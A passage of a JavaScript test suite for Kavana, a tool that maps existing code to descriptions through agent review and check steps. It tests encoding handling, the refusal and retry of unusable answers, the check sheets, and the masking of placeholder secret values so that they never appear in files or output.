    J(['app/be.py:3 [route] @app.route("/x")', 'app/be.py:5 [table write] db.execute("INSERT INTO t VALUES (1)")', 'app/le.py:3 [route] @app.route("/x")', 'app/le.py:5 [table write] db.execute("INSERT INTO t VALUES (1)")']));
  same('and the secret', J([listed(r.out, 'texts that look like a secret'), r.out.includes('utf16-token-123'), r.out.includes('byte by byte'), r.out.includes('cannot be read')]), J([['kavana/site.kav:4'], false, false, false]));

  const hebrew = Buffer.concat([Buffer.from('# '), Buffer.from([0xf9, 0xec, 0xe5, 0xed]), Buffer.from('\ndef total():\n    return 1\n')]);
  const he = folder({ 'kavana.json': EXISTING, 'app/he.py': hebrew, 'kavana/site.kav': S('website Shop {', '}', 'function ping() {', '    "answer one"', '}', '') });
  const mapped = placesFor(he, { clauses: { 'function:ping/line:1': ['app/he.py:1-3'] }, left: [], gaps: [] });
  ok(mapped.code === 0 && mapped.out.includes('\nread byte by byte, not UTF-8: app/he.py\n') && mapped.out.endsWith('\nthe mapping is complete\n'), 'a Hebrew windows-1255 file is mapped ' + J(mapped.out + mapped.err));
  ok(tool(he, 'verify').out.endsWith('\nthe mapping is complete\n'), 'and found again');
  reviewed(he);
  ok(tool(he, 'record').code === 0 && tool(he, 'verify').code === 0, 'and recorded, for that is no finding');

  const blob = folder({ 'kavana.json': EXISTING, 'app/m.py': 'x = 1\n', 'web/video.ts': Buffer.from([0x47, 0x40, 0x00, 0x10, 0x00]), 'kavana/site.kav': S('website Shop {', '}', 'function ping() {', '    "answer one"', '}', '') });
  const b = placesFor(blob, { clauses: { 'function:ping/line:1': ['app/m.py'] }, left: [], gaps: [] });
  const list = 'NOT READ (1)\n  .ts 1: web/video.ts\n';
  ok(b.code === 0 && b.out.includes('\n' + list) && b.out.endsWith('\nthe mapping is complete for the files that were read\n'), 'a file with NUL bytes is named with the files that are not read, and is no finding ' + J(b.out + b.err));
  reviewed(blob);
  ok(tool(blob, 'record').code === 0, 'and the mapping is recorded');
  const done = tool(blob, 'next');
  ok(first(done.out) === 'DONE: NOTHING CHANGED SINCE THE MAPPING' && done.out.includes(list), 'and next stops nothing: DONE names it ' + J(done.out + done.err));
} catch (e) { crashed(e); }

// ================================================================================================ R22: ordinary words
section('R22: a value counts in a quoted text of the .kav, and a word that the code uses elsewhere not at all');
try {
  const conf = S('DEFAULT_PASSWORD = "password"', 'DB_PASSWORD = "postgres"', 'ADMIN_PASSWORD = "letmeinplease"', 'HOST = "db"', '');
  const kav = (line) => S('@html @python @css', 'website Shop {', '}', '@postgres', 'database Data {', '    table Users {', '        password: text "The password of a user."', '    }', '}', 'function login(name: text) {', '    "' + line + '"', '}', '');
  const answer = { clauses: { 'database:Data/engine': ['app/conf.py:4'], 'table:Users/column:password': ['app/conf.py:1'], 'function:login/line:1': ['app/conf.py:2-3'] }, left: [], gaps: [] };
  const root = folder({ 'kavana.json': EXISTING, 'app/conf.py': conf, 'kavana/site.kav': kav('refuse a wrong name') });
  const r = placesFor(root, answer);
  reviewed(root);
  ok(r.code === 0 && tool(root, 'record').code === 0, '"password" beside a column password, and "postgres" beside @postgres: it records ' + J(r.out + r.err));
  const found = (line, more = '') => { put(root, { 'app/conf.py': conf + more, 'kavana/site.kav': kav(line) }); return listed(placesFor(root, answer).out, 'texts that look like a secret'); };
  same('"letmeinplease" quoted in a description is found', J(found('refuse letmeinplease as a password')), J(['kavana/site.kav:11']));
  same('inside a longer word it is not', J(found('refuse xletmeinpleasex and letmeinplease2')), J([]));
  same('"postgres" quoted, where no other code says postgres', J(found('the user postgres may not sign in')), J(['kavana/site.kav:11']));
  same('where other code says it, it is a word and no secret', J(found('the user postgres may not sign in', '# the postgres server\n')), J([]));
} catch (e) { crashed(e); }

// ================================================================================================ R23: nothing to leave out
section('R23: blank lines and empty files are nothing to leave out, and stand in no inventory');
try {
  const root = folder({ 'kavana.json': EXISTING, 'app/__init__.py': '', 'app/blank.py': '\n\n  \n', 'app/m.py': 'def f():\n    return 1\n\n\nX = 1\n',
    'kavana/site.kav': S('website Shop {', '}', 'function ping() {', '    "answer one"', '}', '') });
  const clauses = { 'function:ping/line:1': ['app/m.py:1-2', 'app/m.py:5'] };
  const named = placesFor(root, { clauses, left: [{ at: 'app/__init__.py', why: 'setup', says: 'Empty.' }, { at: 'app/__init__.py:1-9', why: 'dead', says: 'x' }, { at: 'app/blank.py:1-2', why: 'dead', says: 'x' }, { at: 'app/m.py:3-4', why: 'dead', says: 'x' }], gaps: [] });
  ok(named.code === 0 && J(JSON.parse(read(root, '.kavana/places.json')).left) === '[]', 'named in "left", they are dropped without a word ' + J(named.out + named.err));
  ok(placesFor(root, { clauses, left: [], gaps: [] }).code === 0, 'not named at all, the mapping is complete too');
  const clause = placesFor(root, { clauses: { 'function:ping/line:1': ['app/m.py:1-2', 'app/m.py:5', 'app/m.py:3-4', 'app/__init__.py'] }, left: [], gaps: [] });
  same('for a clause they stay an error', J(listed(clause.out, 'places that are not in the code')), J(['function:ping/line:1: app/m.py:3-4 holds only blank lines', 'function:ping/line:1: app/__init__.py:1-0 holds only blank lines']));
  plan(root);
  const step = tool(root, 'next');
  same('the inventory and the count of the step leave them out', J([first(step.out), read(root, '.kavana/reverse/inventory.md').split('\n\n')[0]]), J(['STEP: OUTLINE   (1 file, 3 lines of code)', 'FILES\nWays in and out are found by their common forms. There may be others: look for them as you read.\napp/m.py   3 lines']));
  const bare = folder({ 'kavana.json': EXISTING, 'app/__init__.py': '' });
  same('nothing but empty files: there is no code to map', first(tool(bare, 'next').out), 'STOP: THERE IS NO CODE TO MAP. Nothing was written.');
} catch (e) { crashed(e); }

// ================================================================================================ step 5: the review
section('step 5: the request of the reviewer of existing code');
try {
  const root = atReview();
  const request = read(root, '.kavana/review-request.md'), at = request.indexOf('\nADDRESSES\n');
  const built = folder({ 'kavana.json': J({ source: 'kavana' }), 'kavana/site.kav': SITE_DONE, 'kavana/store.kav': STORE });
  const old = tool(built, 'review', 'request', '--all').out, oldAt = old.indexOf('\nADDRESSES\n');
  const mine = request.slice(0, at).split('\n'), theirs = old.slice(0, oldAt).split('\n').filter((x) => x.trim());
  ok(theirs.length > 10 && !theirs.some((x) => mine.includes(x)), 'no line of the old opening is in it ' + J(theirs.filter((x) => mine.includes(x))));
  ok(mine[0].startsWith('You are reviewing a Kavana project that describes code which exists already. Nothing is built from it.') && mine.includes('Copy "source" exactly.') &&
    mine.includes('  "descriptions": [ { "id": "d1", "intent": "..." } ],'), 'it has its own opening and answer format ' + J(mine.slice(0, 3)));
  // a part of the request: up to the next empty line, and SOURCE to the end
  const part = (text, head) => { const i = text.indexOf('\n' + head); return text.slice(i, head === 'SOURCE\n' ? undefined : text.indexOf('\n\n', i + 1)); };
  for (const head of ['ADDRESSES\n', 'WAITING (', 'REVIEWED (', 'SOURCE\n']) same('under ' + head.split(/[ \n]/)[0] + ' it says what the request of a build says', part(request, head), part(old, head));
  ok(!request.includes('\nCOLUMNS THAT WAIT FOR A PATTERN') && old.includes('\nCOLUMNS THAT WAIT FOR A PATTERN'), 'and no column waits for a pattern');
  same('kavana review request prints the same', tool(root, 'review', 'request').out, request);
} catch (e) { crashed(e); }

section('step 5: every answer that cannot be used is refused, by the step and by review apply');
try {
  const root = atReview();
  const request = () => read(root, '.kavana/review-request.md');
  const d1 = (more) => (a) => ({ ...a, descriptions: a.descriptions.map((d, i) => (i ? d : { ...d, ...more })) });
  const cases = [
    ['a verdict that is not ready', (a) => ({ ...a, verdict: 'blocked' }), 'the verdict is "blocked", and it is "ready": nothing is built from this project'],
    ['an "unclear"', d1({ unclear: 'What is a tool?' }), 'it answers a description with "unclear": give its intent line, as the human line says it'],
    ['a blocker', (a) => ({ ...a, findings: [{ at: 'site', kind: 'vague', level: 'blocker', message: 'm', question: 'q' }] }), 'a finding has the level "blocker", and every finding is a "question"'],
    ['agent lines', d1({ agent: ['Newest first.'] }), 'it gives agent lines or decisions: give none, for the code is there already'],
    ['decisions', d1({ decisions: ['Newest first.'] }), 'it gives agent lines or decisions: give none, for the code is there already'],
    ['"columns"', (a) => ({ ...a, columns: [{ table: 'Tools', name: 'x', type: 'text' }] }), 'it gives "columns": give none, for the code is there already'],
    ['"entries"', (a) => ({ ...a, entries: ['x'] }), 'it gives "entries": give none, for the code is there already'],
    ['"duplicates"', (a) => ({ ...a, duplicates: [['a', 'b']] }), 'it gives "duplicates": give none, for the code is there already']
  ];
  const source = () => [read(root, 'kavana/site.kav'), read(root, 'kavana/store.kav'), there(root, '.kavana/review.json')];
  const was = source();
  for (const [label, change, why] of cases) {
    reviewAnswer(root, change);
    const by = tool(root, 'review', 'apply', path.join(root, '.kavana/review-answer.json'));
    const r = tool(root, 'next', '--retry');
    same(label, J([by.code, by.err, first(r.out), r.out.split('\n')[1], request().includes('\nYOUR LAST ANSWER WAS NOT APPLIED\n' + why + '\n'), state(root).reviewFails, source()]),
      J([1, 'kavana: the answer was not applied: ' + why + '. Nothing was written.\n', 'STEP: REVIEW   (the descriptions of the existing code)', 'The reviewer\'s last answer could not be used: ' + why, true, 1, was]));
  }
  ok(there(root, '.kavana/review-answer.last.json') && !there(root, '.kavana/review-answer.json'), 'an answer that was read is kept as review-answer.last.json');
  reviewAnswer(root, (a) => ({ ...a, descriptions: a.descriptions.slice(1) }));
  tool(root, 'next', '--retry');
  ok(request().includes('\nYOUR LAST ANSWER WAS NOT APPLIED\nit gave no intent line for 1 of the descriptions under WAITING\n') && state(root).reviewFails === 1,
    'an answer that leaves a description out counts too, and what waits is asked again ' + J(request().slice(request().indexOf('YOUR'), request().indexOf('ADDRESSES'))));
  ok([...request().matchAll(/^ {2}d\d+ /gm)].length === 1, 'the others have their intent line');
  reviewAnswer(root, (a) => ({ ...a, verdict: 'blocked' }));
  tool(root, 'next');
  reviewAnswer(root, () => 'no answer');
  const third = tool(root, 'next');
  ok(third.out.startsWith('STOP: THE REVIEWER\'S ANSWER COULD NOT BE USED, THREE TIMES\n') && third.out.endsWith('\n\n' + ONCE + '\n' + NEXT(root, ' --retry') + '\n') && state(root).reviewFails === 3,
    'the third time the run stops ' + J(third.out + third.err));
  same('and stays stopped', tool(root, 'next').out, third.out);
  const retried = tool(root, 'next', '--retry');
  ok(first(retried.out) === 'STEP: REVIEW   (the descriptions of the existing code)' && state(root).reviewFails === 0, '--retry asks again ' + J(retried.out));
  reviewAnswer(root);
  same('a good answer goes on to the check', tool(root, 'next').out, CHECK_STEP(root, 0, 2, ['pages', 'store']));
  ok(read(root, 'kavana/site.kav').includes('intent: "Say what the code does."') && JSON.parse(read(root, '.kavana/review.json')).summary === 'A list of tools.', 'the intent lines and the review are written');
} catch (e) { crashed(e); }

section('step 5: a first mapping goes on past long agent lines, and @auth stops nothing');
try {
  const long = atReview();
  put(long, { 'kavana/site.kav': SITE_DONE.replace('"a form that adds a tool by its name"', '{ human: "a form that adds a tool by its name", intent: "A form.", agent: "' + 'word '.repeat(30) + '" }') });
  const on = tool(long, 'next'), wrapped = read(long, 'kavana/site.kav');
  ok(first(on.out).startsWith('STEP: REVIEW') && wrapped.includes('// MARK wrapped: an agent line of 149 characters is in the 2 lines below') && [...wrapped.matchAll(/agent: +"([^"]*)"/g)].every((m) => m[1].length <= 120),
    'agent lines over the limit stop nothing: they are wrapped and marked ' + J([on.out, on.err, wrapped]));

  const auth = atMap();
  pages(auth, PAGES_ANSWER, SITE_DONE.replace('    page ToolsPage', '    @auth\n    page ToolsPage'));
  store(auth);
  tool(auth, 'next');
  const r = toDone(auth);
  ok(first(r.out) === 'DONE: THE CODE IS MAPPED TO KAVANA. No file of the code was changed.', '@auth goes all the way ' + J(r.out + r.err));
} catch (e) { crashed(e); }

// ================================================================================================ step 6: the check
section('step 6: the sheets');
try {
  const root = atReview();
  const step = atCheck(root);
  same('both sheets at once', J([step.code, step.out, step.err]), J([0, CHECK_STEP(root, 0, 2, ['pages', 'store']), '']));
  same('the sheet of a slice', sheet(root, 'store'), S('# Check sheet: store', 'answer: ' + slash(root) + '/.kavana/reverse/check/store.txt', '', '## ANSWER QUESTION 1 FOR THESE',
    'database:ShedData/engine    app/schema.sql:1-1', '    [engine]', '        declared  sqlite', 'table:Tools/column:name    app/schema.sql:3-6', '    [column:name]', '        declared  name: text "The name of the tool."', '',
    '## ALREADY CHECKED, for question 2 only', 'none', '', '## LOOK HERE FOR QUESTIONS 2 AND 3', 'all of the code below', '',
    '## LEFT OUT', 'app/static/style.css:1-2    style    "The look of the page."', '', '## CODE',
    '### app/schema.sql', '   1  DROP TABLE IF EXISTS tool;', '   2  ', '   3  CREATE TABLE tool (', '   4    id INTEGER PRIMARY KEY AUTOINCREMENT,', '   5    name TEXT NOT NULL', '   6  );',
    '### app/static/style.css', '   1  body { font-family: sans-serif; }', '   2  h1 { color: #333; }', ''));
  const sheetPages = sheet(root, 'pages');
  ok(sheetPages.includes('\nfunction:addTool/line:1    app/main.py:14-18\n    [line:1]\n        human    refuse an empty name with the message Name is required\n        intent   Say what the code does.\n') &&
    sheetPages.includes('\n### app/main.py\n   1  from flask import') && sheetPages.includes('\n  30      return redirect("/")\n### app/templates/index.html\n   1  <!doctype html>\n'), 'a place has its description, and the code of the slice is whole ' + J(sheetPages));
  same('a repeated call writes the same sheets', J([tool(root, 'next').out, sheet(root, 'pages')]), J([step.out, sheetPages]));

  // a description that fails: its slice alone is mapped again, reviewed again and asked again
  checked(root, { pages: 'function:addTool/line:1: the description says the message, and the code says another\n', store: 'passed\n' });
  const back = tool(root, 'next');
  same('a failed place goes back to its slice', J([back.out, sent(root, 'pages'), state(root).check.rounds]), J([MAP_STEP(root, 1, 2, ['pages']), [AGAIN('pages'), 'function:addTool/line:1: the description says the message, and the code says another'], 1]));
  ok(there(root, '.kavana/reverse/check/pages.last.txt') && !there(root, '.kavana/reverse/check/pages.txt'), 'the answer of the checker is kept as .last.txt');
  pages(root, PAGES_ANSWER, read(root, 'kavana/site.kav').replace('refuse an empty name with the message Name is required', 'refuse an empty name with the message Name is required and answer 400'));
  const reviewAgain = tool(root, 'next');
  const request = read(root, '.kavana/review-request.md');
  ok(reviewAgain.out === REVIEW_STEP(root) && /\nWAITING \(0\)\n[\s\S]*\nREVIEWED \(1\) /.test(request) && request.includes('function:addTool/line:1') && request.includes('Copy "source" and "about" exactly.'),
    'only what the mapper changed is reviewed again ' + J(reviewAgain.out + request.slice(request.indexOf('WAITING'), request.indexOf('ENTRY'))));
  same('and only it is checked again', atCheck(root).out, CHECK_STEP(root, 1, 2, ['pages']));
  const again = sheet(root, 'pages');
  const asked = again.slice(0, again.indexOf('## ALREADY CHECKED'));
  ok(asked.includes('\n## ANSWER QUESTION 1 FOR THESE\nfunction:addTool/line:1    app/main.py:14-18\n    [line:1]\n') && again.includes('and answer 400') && !asked.includes('page:ToolsPage') &&
    again.includes('\n## ALREADY CHECKED, for question 2 only\npage:ToolsPage/route    no code of its own') &&
    again.includes('\n## LOOK HERE FOR QUESTIONS 2 AND 3\napp/main.py:14-18\n\n## LEFT OUT\nnone\n'), 'its sheet asks for that place and for its lines alone ' + J(again));

  // MISSING and LEFT
  checked(root, { pages: '- MISSING app/main.py:16-16: reads a name without trimming\n2) `LEFT app/main.py:1-5`: it is not setup\n' });
  const missed = tool(root, 'next');
  same('MISSING and LEFT go to the slice', J([missed.out, sent(root, 'pages')]), J([MAP_STEP(root, 1, 2, ['pages'], ['pages']), [AGAIN('pages'), 'MISSING app/main.py:16-16: reads a name without trimming', 'LEFT app/main.py:1-5: it is not setup']]));
  pages(root, PAGES_ANSWER, read(root, 'kavana/site.kav'));
  same('the mapping as it was is asked again', tool(root, 'next').out, CHECK_STEP(root, 1, 2, ['pages']));
  const lines = sheet(root, 'pages');
  ok(lines.includes('\n## ANSWER QUESTION 1 FOR THESE\nnone\n\n## ALREADY CHECKED, for question 2 only\npage:ToolsPage/route    ') && lines.includes('\nfunction:addTool/line:1    app/main.py:14-18\n') &&
    lines.includes('\n## LOOK HERE FOR QUESTIONS 2 AND 3\napp/main.py:1-5\napp/main.py:16-16\n\n## LEFT OUT\napp/main.py:1-5    setup    "Imports and the app."\n'),
    'for the lines that failed, and the entry that did ' + J(lines));
  checked(root, { pages: 'passed' });
  same('and passed ends the slice', first(tool(root, 'next').out), 'DONE: THE CODE IS MAPPED TO KAVANA. No file of the code was changed.');
} catch (e) { crashed(e); }

section('step 6: an answer that cannot be used, two rounds, --retry and --ok');
try {
  const root = atReview();
  atCheck(root);
  checked(root, { pages: 'function:nobody: says nothing\n', store: 'passed' });
  const twice = tool(root, 'next');
  same('a line that names nothing on the sheet: asked once more', twice.out, CHECK_STEP(root, 1, 2, ['pages']));
  ok(sheet(root, 'pages').split('\n')[2] === 'YOUR LAST ANSWER COULD NOT BE USED: this line is none of the three forms, or names something that is not on the sheet: function:nobody: says nothing', 'and the sheet says why ' + J(sheet(root, 'pages').split('\n')[2]));
  checked(root, { pages: '\n' });
  const stop = tool(root, 'next');
  same('then the run stops', stop.out, S('STOP: THE ANSWER OF THE CHECKER COULD NOT BE USED, TWICE', 'pages: the answer is empty: it is the word passed, or one line for each failure', '',
    ONCE, NEXT(root, ' --retry'), ''));
  same('and stays stopped', tool(root, 'next').out, stop.out);
  same('--retry asks again, on Opus', tool(root, 'next', '--retry').out, CHECK_STEP(root, 1, 2, ['pages'], ['pages']));

  const fail = () => { checked(root, { pages: 'function:addTool/line:2: the description says save, and the code does more\n' }); return tool(root, 'next'); };
  const mapAgain = () => { pages(root, PAGES_ANSWER, read(root, 'kavana/site.kav')); return tool(root, 'next'); };
  same('the first round', fail().out, MAP_STEP(root, 1, 2, ['pages']));
  mapAgain();
  same('the second round', fail().out, MAP_STEP(root, 1, 2, ['pages'], ['pages']));
  mapAgain();
  const third = fail();
  const LINE = 'function:addTool/line:2: the description says save, and the code does more';
  ok(first(third.out) === 'DONE: THE CODE IS MAPPED TO KAVANA. THE CHECK STILL DISAGREES: see THE CHECK DISAGREES. No file of the code was changed.' && third.out.includes('\n\nTHE CHECK DISAGREES (1)\n  ' + LINE + '\n\nTell the user all of this in plain words.') &&
    J(state(root).open) === J([LINE]) && state(root).done === true && there(root, 'kavana/kavana-map.json') && !/^STOP/m.test(third.out),
    'after two rounds it is recorded, the lines are kept in "open", and the first line says so: no stop ' + J(third.out + third.err));
} catch (e) { crashed(e); }

// ================================================================================================ step 7 and after
section('step 7: recorded, the two pages, and what is told');
try {
  const root = folder(APP), code = () => snapshot(root, KAVANA_OWN);
  const before = code();
  tool(root, 'init', '--existing'); plan(root); tool(root, 'next'); outliner(root); tool(root, 'next'); pages(root); store(root); tool(root, 'next');
  reviewAnswer(root, (a) => ({ ...a, findings: [{ at: 'function:removeTool/line:1', kind: 'missing', level: 'question', message: 'Anybody may remove any tool.', question: 'Is that meant?' }] }));
  tool(root, 'next');
  checked(root, { pages: 'passed.', store: 'PASSED\n' });
  const done = tool(root, 'next');
  same('DONE', J([done.code, done.err, done.out]), J([0, '', S('DONE: THE CODE IS MAPPED TO KAVANA. No file of the code was changed.', '',
    '44 lines of code in 4 files · 40 lines of Kavana · 7 descriptions with a place · left out: 17% (style sheets not counted)', 'the mapping: kavana/kavana-map.json',
    'Kavana did not build this code and did not check these protections.', '', ...PAGES_LINES(root), '',
    'QUESTIONS (1)', '  f1  function:removeTool/line:1: Anybody may remove any tool. Is that meant?', '',
    'WHAT KAVANA HAS NO WORD FOR (1)', '  table:Tools: The id of a tool is made by the database.', '',
    'LEFT OUT (3)', '  app/main.py:1-5  setup  Imports and the app.', '  app/static/style.css:1-2  style  The look of the page.', '  app/templates/index.html:1-4  plumbing  The head of the page.', '',
    'What Kavana had no way for in this project is listed in .kavana/missing.md. Nothing sends it.', '',
    'Tell the user all of this in plain words. To go on: change the code and run this again, or ask for a change in the Kavana files.', '')]));
  ok(['kavana/kavana-map.json', '.kavana/ide/before-review.html', '.kavana/ide/after-review.html', '.kavana/review.json', '.kavana/built-source.json', '.kavana/reverse.json'].every((f) => there(root, f)) &&
    !['.kavana/reverse', '.kavana/places.json', '.kavana/review-request.md', '.kavana/review-answer.json', '.kavana/review-answer.last.json'].some((f) => there(root, f)),
    'the mapping and the pages are there, and the files of the agents are gone ' + J(fs.readdirSync(path.join(root, '.kavana'))));
  same('the run is done', J([state(root).done, state(root).open, state(root).slices.map((s) => s.name), Object.keys(state(root).checked).length]), J([true, [], ['pages', 'store'], 11]));
  ok(tool(root, 'verify').out.endsWith('\nthe mapping is complete\n'), 'kavana verify passes on the mapping');
  same('every file of the app is as it was, byte for byte', code(), before);

  const after = tool(root, 'next');
  same('a later call with nothing changed', J([after.code, after.out]), J([0, S('DONE: NOTHING CHANGED SINCE THE MAPPING', '', ...PAGES_LINES(root), '')]));
  fs.rmSync(path.join(root, '.kavana'), { recursive: true });
  same('and on another machine, with the mapping alone', tool(root, 'next').out, after.out);

  put(root, { 'kavana/site.kav': read(root, 'kavana/site.kav').replace('save the tool, then show the list again', 'save the tool twice') });
  put(root, { 'app/new.py': 'x = 1\n', 'app/main.py': APP['app/main.py'] + '# more\n' });
  const was = snapshot(root), changedSince = tool(root, 'next');
  same('a changed source is reviewed before it is built, and no code is touched', J([changedSince.code, changedSince.out, snapshot(root, ['.kavana']) === was.split('\n').filter((x) => !x.startsWith('.kavana')).join('\n')]), J([0, REVIEW_BUILD(root), true]));
  ok(J(state(root).update.build) === J([{ unit: 'function:addTool', what: '~' }]), 'its build list: the call before kept the old text on this machine ' + J(state(root).update.build));
} catch (e) { crashed(e); }

section('kavana verify --sheets');
try {
  const root = atReview();
  atCheck(root);
  checked(root, { pages: 'passed', store: 'passed' });
  tool(root, 'next');
  const outside = () => snapshot(root, ['.kavana/reverse']);
  const was = outside(), r = tool(root, 'verify', '--sheets');
  const made = (name) => 'sheet: ' + slash(root) + '/.kavana/reverse/check/' + name + '.md';
  same('one sheet for each Kavana file', J([r.code, r.out, r.err]), J([0, S(made('site.kav'), made('store.kav'), ''), '']));
  ok(outside() === was, 'and nothing else changes');
  const all = sheet(root, 'site.kav');
  ok(all.startsWith('# Check sheet: site.kav\nanswer: ' + slash(root) + '/.kavana/reverse/check/site.kav.txt\n\n## ANSWER QUESTION 1 FOR THESE\npage:ToolsPage/route    no code of its own: say only whether the code below contradicts it\n    [route]\n        declared  /\n        who may use it: everyone\npage:ToolsPage/webpart:1    app/main.py:8-11, app/templates/index.html:9-15\n') &&
    ['webpart:2    app/templates/index.html:5-8', 'function:addTool/line:1    ', 'function:addTool/line:2    ', 'function:removeTool/line:1    '].every((x) => all.includes(x)) &&
    all.includes('\n## ALREADY CHECKED, for question 2 only\nnone\n\n## LOOK HERE FOR QUESTIONS 2 AND 3\nall of the code below\n'), 'with every place, also the ones that passed ' + J(all));
  put(root, { '.kavana/reverse/check/site.kav.txt': 'passed', 'kavana/site.kav': read(root, 'kavana/site.kav').replace('remove the tool with this id', 'keep the tool with this id') });
  tool(root, 'verify', '--sheets');
  ok(sheet(root, 'site.kav').includes('keep the tool with this id') && !there(root, '.kavana/reverse/check/site.kav.txt'), 'again: the sheets show the source as it is, and old answers go');

  const running = atReview();
  atCheck(running);
  const mid = () => [sheet(running, 'pages'), sheet(running, 'store'), read(running, '.kavana/reverse.json')];
  const kept = mid();
  tool(running, 'verify', '--sheets');
  ok(J(mid()) === J(kept), 'during a run, the sheets of the run and its state are left as they are');

  const built = folder({ 'kavana.json': J({ source: 'kavana' }), 'kavana/site.kav': 'website W {\n}\n' }), b = tool(built, 'verify', '--sheets');
  same('not for a project that Kavana builds', J([b.code, b.out, b.err]), J([2, '', 'kavana: kavana verify --sheets is for a project that describes existing code. Nothing was done.\n']));
  const none = folder({ 'kavana.json': EXISTING, 'kavana/site.kav': 'website W {\n}\n', 'app/a.py': 'x = 1\n' }), n = tool(none, 'verify', '--sheets');
  same('and not before anything is mapped', J([n.code, n.err]), J([2, 'kavana: nothing is mapped yet: run  kavana places <answer.json>\n']));
} catch (e) { crashed(e); }

// ================================================================================================ R24 to R30: after the check of steps 1 to 4
section('R24: the forms in which a secret is given, also over several lines');
try {
  const settings = S('import os', '', 'SECRET_KEY = os.environ.get("SECRET_KEY", "Zq81-get-fallback")', 'API_TOKEN = os.getenv("API_TOKEN") or "Zq81-or-fallback"',
    'DATABASE = "Server=db;User=sa;Password=Zq81-conn;"', 'private_key = ("Zq81-paren-value")', 'passphrase = """Zq81-triple-value"""', 'DB = connect("dbname=x password=Zq81realpw")',
    'ACCESS_KEY = os.environ.get(', '    "ACCESS_KEY",', '    "Zq81-three-lines")', 'errors["password"] = "Password is required."', 'key = request.form["password"]', '',
    'def login(password):', '    return query("SELECT name FROM user")', '');
  const config = 'const secret = process.env.JWT_SECRET || "Zq81-bar-fallback";\n';
  const VALUES = ['Zq81-get-fallback', 'Zq81-or-fallback', 'Zq81-conn', 'Zq81-paren-value', 'Zq81-triple-value', 'Zq81realpw', 'Zq81-three-lines', 'Zq81-bar-fallback'];
  const kav = (lines) => S('@html @python @css', 'website Shop {', '}', 'function keys() {', ...lines.map((x) => '    "' + x + '"'), '}', '');
  const files = { 'kavana.json': EXISTING, 'app/settings.py': settings, 'app/config.js': config };
  const answer = (n) => ({ clauses: Object.fromEntries(Array.from({ length: n }, (_, i) => ['function:keys/line:' + (i + 1), ['app/settings.py:1-13', 'app/config.js']])),
    left: [{ at: 'app/settings.py:15-16', why: 'not-in-kavana', says: 'Signs in.' }], gaps: [] });
  const found = folder({ ...files, 'kavana/shop.kav': kav([...VALUES.map((v) => 'use ' + v), 'answer with Password is required.']) });
  same('M6 finds each of them in a .kav, and not the message', J(listed(placesFor(found, answer(9)).out, 'texts that look like a secret')), J(VALUES.map((v, i) => 'kavana/shop.kav:' + (i + 5))));

  const root = folder(files), printed = [], written = [];
  const run = (...args) => { const r = tool(root, ...args); printed.push(r.out, r.err); return r; };
  const collect = () => (function walk(at) {
    for (const e of fs.readdirSync(path.join(root, at), { withFileTypes: true })) {
      const f = at ? at + '/' + e.name : e.name;
      if (e.isDirectory()) { if (f !== 'app') walk(f); } else written.push([f, read(root, f)]);
    }
  })('');
  run('init', '--existing'); plan(root, (r, ...a) => run(...a)); run('next');
  outliner(root, { slices: [{ name: 'all', kav: ['kavana/shop.kav'], code: ['app/settings.py', 'app/config.js'] }] }, { 'kavana/shop.kav': kav(['to map']) });
  run('next');
  mapper(root, 'all', answer(1), { 'kavana/shop.kav': kav(['read the keys']) });
  same('the mapping passes', run('next').out, REVIEW_STEP(root));
  collect();
  reviewAnswer(root);
  run('next');
  const masked = sheet(root, 'all');
  ok(['\n   3  SECRET_KEY = os.environ.get("SECRET_KEY", "…")\n', '\n   4  API_TOKEN = os.getenv("API_TOKEN") or "…"\n', '\n   5  DATABASE = "Server=db;User=sa;Password=…;"\n', '\n  11      "…")\n',
    '\n  12  errors["password"] = "Password is required."\n', '\n  13  key = request.form["password"]\n', '\n  16      return query("SELECT name FROM user")\n'].every((x) => masked.includes(x)),
    'the sheet hides the values, and shows the code around them ' + J(masked));
  run('verify', '--sheets'); collect();
  checked(root, { all: 'passed' });
  run('next'); run('verify', '--json'); collect();
  const leaks = [];
  for (const v of VALUES) for (const [name, text] of written.concat(printed.map((t, i) => ['output ' + i, t]))) if (text.includes(v)) leaks.push(v + ' in ' + name);
  ok(!leaks.length && state(root).done === true && ['kavana/kavana-map.json', '.kavana/review-request.md', '.kavana/reverse/check/all.md', '.kavana/reverse/map/all-request.md'].every((f) => written.some(([n]) => n === f)),
    'no value stands in any file that the run wrote, nor in the output ' + J(leaks));
} catch (e) { crashed(e); }

section('R25: --ok maps again the slice whose answer names a changed file');
try {
  const STORE_FAR = changed(STORE_ANSWER, (a) => { a.clauses['database:ShedData/engine'] = ['app/schema.sql:1', 'app/main.py:3']; });
  const root = atMap();
  pages(root); store(root, STORE_FAR);
  same('a place in a file of the other slice', tool(root, 'next').out, REVIEW_STEP(root));
  put(root, { 'app/main.py': '# one\n# two\n' + APP['app/main.py'] });
  tool(root, 'next');
  const took = tool(root, 'next', '--ok');
  same('both are asked again', J([took.out, sent(root, 'pages'), sent(root, 'store')]), J([MAP_STEP(root, 0, 2, ['pages', 'store']),
    [AGAIN('pages'), 'the code of app/main.py changed since that answer: take every line number from the files as they are now'],
    [AGAIN('store'), 'the code of app/main.py changed since that answer: take every line number from the files as they are now']]));
  const moved = JSON.parse(JSON.stringify(PAGES_ANSWER).replace(/app\/main\.py:(\d+)-(\d+)/g, (m, a, b) => 'app/main.py:' + (Number(a) + 2) + '-' + (Number(b) + 2)));
  moved.left[0].at = 'app/main.py:1-7';
  pages(root, moved);
  same('the old answer of the other one is not taken', tool(root, 'next').out, MAP_STEP(root, 1, 2, ['store']));
} catch (e) { crashed(e); }

section('R26: a new file joins one slice');
try {
  const root = atMap();
  pages(root); store(root);
  tool(root, 'next');
  put(root, { 'app/static/site.js': 'console.log("x");\n' });
  tool(root, 'next');
  const took = tool(root, 'next', '--ok');
  const request = read(root, '.kavana/reverse/map/store-request.md');
  ok(took.out === MAP_STEP(root, 1, 2, ['store']) && request.includes('\nyour code:    app/schema.sql, app/static/style.css, app/static/site.js\n') &&
    J(sent(root, 'store')) === J([AGAIN('store'), 'app/static/site.js is new and is now part of your code']), 'the slice with the most files in its folder, alone, and its request names it ' + J([took.out, sent(root, 'store')]));
  put(root, { 'app/static/img/a.js': 'x = 1;\n', 'lib/z.py': 'z = 1\n', 'app/static/empty.js': '\n' });
  tool(root, 'next');
  tool(root, 'next', '--ok');
  same('else the nearest folder above, else the first; an empty file joins none', J(state(root).slices.map((s) => [s.name, s.code.slice(2)])),
    J([['pages', ['lib/z.py']], ['store', ['app/static/site.js', 'app/static/img/a.js']]]));
  const early = atOutline();
  put(early, { 'app/more.py': 'y = 1\n' });
  tool(early, 'next');
